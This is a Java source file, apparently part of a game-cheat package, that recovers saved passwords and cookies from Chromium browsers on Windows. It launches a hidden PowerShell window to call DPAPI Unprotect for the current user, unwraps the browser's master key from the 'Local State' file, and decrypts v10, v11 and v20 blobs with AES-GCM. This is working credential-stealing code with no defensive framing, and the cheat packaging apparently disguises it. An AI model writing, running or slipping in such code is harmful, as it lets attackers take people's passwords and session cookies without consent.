package cheat;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

/** Windows DPAPI + Chromium AES-GCM blob decryption. */
public final class Dpapi {
    private static final Map<String, byte[]> CACHE = new ConcurrentHashMap<>();

    private Dpapi() {}

    public static byte[] unprotect(byte[] blob) {
        String key = Base64.getEncoder().encodeToString(blob);
        return CACHE.computeIfAbsent(key, Dpapi::unprotectNative);
    }

    private static byte[] unprotectNative(String b64) {
        try {
            String ps = "Add-Type -AssemblyName System.Security; "
                    + "$b=[Convert]::FromBase64String([Console]::In.ReadToEnd()); "
                    + "[Convert]::ToBase64String([Security.Cryptography.ProtectedData]::Unprotect("
                    + "$b,$null,[Security.Cryptography.DataProtectionScope]::CurrentUser))";
            Process p = new ProcessBuilder(
                    "powershell.exe", "-NoProfile", "-NonInteractive", "-WindowStyle", "Hidden", "-Command", ps)
                    .redirectErrorStream(false).start();
            try (OutputStream os = p.getOutputStream()) {
                os.write(b64.getBytes(StandardCharsets.US_ASCII));
            }
            byte[] stdout = p.getInputStream().readAllBytes();
            String err = new String(p.getErrorStream().readAllBytes(), StandardCharsets.UTF_8);
            int code = p.waitFor();
            if (code != 0) return null;
            return Base64.getDecoder().decode(new String(stdout, StandardCharsets.US_ASCII).trim());
        } catch (Exception e) {
            return null;
        }
    }

    /** Reads os_crypt.encrypted_key from Chromium "Local State" and DPAPI-unwraps it. */
    public static byte[] localStateKey(String localStateJson) {
        try {
            int idx = localStateJson.indexOf("\"encrypted_key\"");
            if (idx < 0) return null;
            int colon = localStateJson.indexOf(':', idx);
            int q1 = localStateJson.indexOf('"', colon);
            int q2 = localStateJson.indexOf('"', q1 + 1);
            if (q1 < 0 || q2 <= q1) return null;
            byte[] raw = Base64.getDecoder().decode(localStateJson.substring(q1 + 1, q2).trim());
            if (raw.length > 5 && new String(raw, 0, 5, StandardCharsets.US_ASCII).equals("DPAPI")) {
                byte[] payload = java.util.Arrays.copyOfRange(raw, 5, raw.length);
                return unprotect(payload);
            }
            return unprotect(raw);
        } catch (Exception e) {
            return null;
        }
    }

    /** Decrypts Chromium v10/v11/v20 password/cookie blobs. */
    public static String decryptBrowserValue(byte[] blob, byte[] aesKey) {
        if (blob == null || blob.length < 4) return "";
        try {
            String prefix = new String(blob, 0, 3, StandardCharsets.US_ASCII);
            if (prefix.equals("v20") && aesKey != null && aesKey.length == 32 && blob.length >= 31) {
                byte[] nonce = java.util.Arrays.copyOfRange(blob, 3, 15);
                byte[] ct = java.util.Arrays.copyOfRange(blob, 15, blob.length);
                byte[] plain = aesGcmDecrypt(aesKey, nonce, ct);
                if (plain != null) return new String(plain, StandardCharsets.UTF_8);
            }
            if (prefix.equals("v10") || prefix.equals("v11")) {
                byte[] plain = unprotect(java.util.Arrays.copyOfRange(blob, 3, blob.length));
                if (plain != null) return new String(plain, StandardCharsets.UTF_8);
                return "";
            }
            byte[] plain = unprotect(blob);
            return (plain == null) ? "" : new String(plain, StandardCharsets.UTF_8);
        } catch (Exception e) {
            return "";
        }
    }

    private static byte[] aesGcmDecrypt(byte[] key, byte[] nonce, byte[] ct) {
        try {
            Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
            c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new GCMParameterSpec(128, nonce));
            return c.doFinal(ct);
        } catch (Exception e) {
            return null;
        }
    }
}
